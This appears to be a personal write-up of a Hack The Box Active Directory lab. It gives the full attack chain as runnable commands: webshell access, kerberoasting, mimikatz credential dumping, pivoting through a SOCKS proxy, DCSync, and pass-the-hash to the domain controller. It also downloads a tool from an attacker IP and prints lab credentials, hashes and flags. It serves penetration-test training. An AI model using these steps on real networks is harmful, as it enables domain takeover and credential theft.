___
Type: HTB_Section
Tags: #htb #section #AD #assessment 
Links: 
___
Our team initiated a penetration test, and found an upload vulnerability in one of the AD network's web servers. He left for us a webshell with the credentials:
`admin:My_W3bsH3ll_P@ssw0rd!` at the `/uploads` directory.
Our mission is to achieve full domain compromise. Aka get the DC.

Let's begin
```
10.129.100.15
```

First step we perform a advanced and aggressive nmap scan:
```
sudo nmap -sV -sC -A -Pn -p- -v 10.129.56.150
```
```
PORT      STATE SERVICE       VERSION                                                         
80/tcp    open  http          Microsoft IIS httpd 10.0                                        
| http-methods:                                                                               
|   Supported Methods: OPTIONS TRACE GET HEAD POST                                            
|_  Potentially risky methods: TRACE                                                          
|_http-title: Site doesn't have a title (text/html).                                          
|_http-server-header: Microsoft-IIS/10.0                                                      
135/tcp   open  msrpc         Microsoft Windows RPC                                           
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn                                   
445/tcp   open  microsoft-ds?                                                                 
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)                         
|_http-server-header: Microsoft-HTTPAPI/2.0                                                   
|_http-title: Not Found                                                                       
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)                         
|_http-title: Not Found                                                                       
|_http-server-header: Microsoft-HTTPAPI/2.0                                                   
49664/tcp open  msrpc         Microsoft Windows RPC                                           
49665/tcp open  msrpc         Microsoft Windows RPC                                           
49666/tcp open  msrpc         Microsoft Windows RPC                                           
49667/tcp open  msrpc         Microsoft Windows RPC                                           
49668/tcp open  msrpc         Microsoft Windows RPC                                           
49669/tcp open  msrpc         Microsoft Windows RPC                                           
49670/tcp open  msrpc         Microsoft Windows RPC
```

We will start by going in the webserver we first access `/uploads`
`http://10.129.100.15/uploads/antak.aspx`
landed on an administrator account, lets enumerate from here.
```
WEB-WIN01.INLANEFREIGHT.LOCAL
```
System does not have any tools installed in it, which is why we will import using HTTP, `powerview.ps1`.
```
PS C:\> Get-Domain
Get-Domain


Forest                  : INLANEFREIGHT.LOCAL
DomainControllers       : {DC01.INLANEFREIGHT.LOCAL}
Children                : {}
DomainMode              : Unknown
DomainModeLevel         : 7
Parent                  : 
PdcRoleOwner            : DC01.INLANEFREIGHT.LOCAL
RidRoleOwner            : DC01.INLANEFREIGHT.LOCAL
InfrastructureRoleOwner : DC01.INLANEFREIGHT.LOCAL
Name                    : INLANEFREIGHT.LOCAL

```

Now lets enumerate for SPNs:
```
Get-DomainUser * -spn | select samaccountname

samaccountname
--------------
azureconnect  
backupjob     
krbtgt        
sqltest       
sqlqa         
sqldev        
svc_sql       
sqlprod 
```

We were tasked with kerberoasting and attempting to crack the hash offline, of the service account `svc_sql`.
```
Get-DomainUser -Identity svc_sql | Get-DomainSPNTicket -Format Hashcat
```
```

SamAccountName       : svc_sql
DistinguishedName    : CN=sqldev,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
ServicePrincipalName : MSSQLSvc/SQL01.inlanefreight.local:1433
TicketByteHexStream  : 
Hash                 : $krb5tgs$23$*svc_sql$INLANEFREIGHT.LOCAL$MSSQLSvc/SQL- (...)
```
`lucky7` is the password found with `rockyou.txt`.

Now we are tasked with moving laterally to MS01.
Encountered the double hop problem, since I am inside a meterpreter shell, so I am not in a RDP interactive session.
Because of this I will have to pass the credentials in a specific way to move laterally:
```
$password = ConvertTo-SecureString 'lucky7' -AsPlainText -Force

$Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\svc_sql', $password)
```
Now we can move:
```
Enter-PSSession -ComputerName MS01.INLANEFREIGHT.LOCAL -Credential $Cred
```
This did work, but it didn't return anything since we are in a non interactive session, because of this we need to `Invoke-Command` explicitly detail what command and it will return.
```
Invoke-Command -ComputerName MS01.INLANEFREIGHT.LOCAL -Credential $Cred -ScriptBlock { type C:\Users\Administrator\Desktop\flag.txt }
```
`spn$_r0ast1ng_on_@n_0p3n_f1re`

Now I'm tasked with finding a cleartext credential, I first tried basic things like viewing the object attributes of users, to see if someone left a cleartext password.
```
Get-DomainUser -Properties samaccountname, description, info, comment | Where-Object { $_.description -ne $null -or $_.info -ne $null -or $_.comment -ne $null } | Select-Object samaccountname, description, info, comment
```

My next guess is I can dump the LSASS, and there I will see a cleartext credential possibly left.
Because I have to do this in the `MS01.INLANEFREIGHT.LOCAL:172.16.6.50`, I want to pivot, and possibly RDP into it.
I will create a route using Metasploit:
```
route add 172.16.6.0 255.255.255.0 1
```
Now prepare a socks proxy:
```
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set SRVPORT 1080
set VERSION 5
```
Run and edit the `etc/proxychains.conf` edited it also to be quiet `quiet_mode` uncommented.

```
proxychains nmap -Pn -p 3389 -A -v 172.16.6.50
```
RDP is open for `MS01.INLANEFREIGHT.LOCAL`:
```
proxychains xfreerdp3 /v:172.16.6.50 /u:svc_sql /p:'lucky7'
```
Lets goooooo, once inside lets find a way to import `mimikatz`

Imported mimikatz to the DC with HTTP. I then Imported python to the DC and from there:
```
python -m http.server 6969
```
and I got the file in the target machine.
Lets dump the LSASS.
```
sekurlsa::logonpasswords
```
```
tpetty:fd37b6fec5704cadabb319cebf9e3a3a
```
HTB however is telling us to find a cleartext version, so we will check a couple places.
`Invoke-WebRequest -Uri "http://10.10.14.215:80/powerview.ps1" -OutFile "C:\powerview.ps1"`
Places to check next:
1. WEB01 webfiles for possible cleartexts
2. GPP passwords
3. passwords left in comments
4. MS01s cmd history
5. kerberoasting all possible SPNs, checking for password reuse

In the end what worked was finding out that I hadn't dumped correctly the secrets in the MS01. I had to impersonate SYSTEM privileges and then attempt to dump things like the lsass or secrets.
```
 .\mimi.exe "privilege::debug" "token::elevate" "lsadump::secrets" "exit"
```
The token elevate function impersonates a SYSTEM privileged user, if we already have a administrator.
`tpetty:Sup3rS3cur3D0m@inU2eR`
Now we are being asked what attack can this user perform? We will scan with BloodHound and see.

![[Pasted image 20260715125255.png]]
We can see that the user we have compromised does indeed have DCSync privileges and we can now compromise the whole domain.
I was having a little issue with BloodHound digesting the files, the trick is to unzip and upload each one individually.

Now we will dump the NTLM hashes with DCSync, and PTH into the DC as admin.
DCSynced the DCs Administrator:
```
Credentials:                                                                                  Hash NTLM: 27dedb1dab4d8545c6e1c66fba077da0                                                   ntlm- 0: 27dedb1dab4d8545c6e1c66fba077da0                                                   ntlm- 1: bdaffbfe64f1fc646a3353be1c2c3c99                                                   lm  - 0: 757743529af55e110994f3c7e3710fc9
```
```
proxychains wmiexec.py INLANEFREIGHT/Administrator@172.16.6.3 -hashes :27dedb1dab4d8545c6e1c66fba077da0
```

`r3plicat1on_m@st3r!`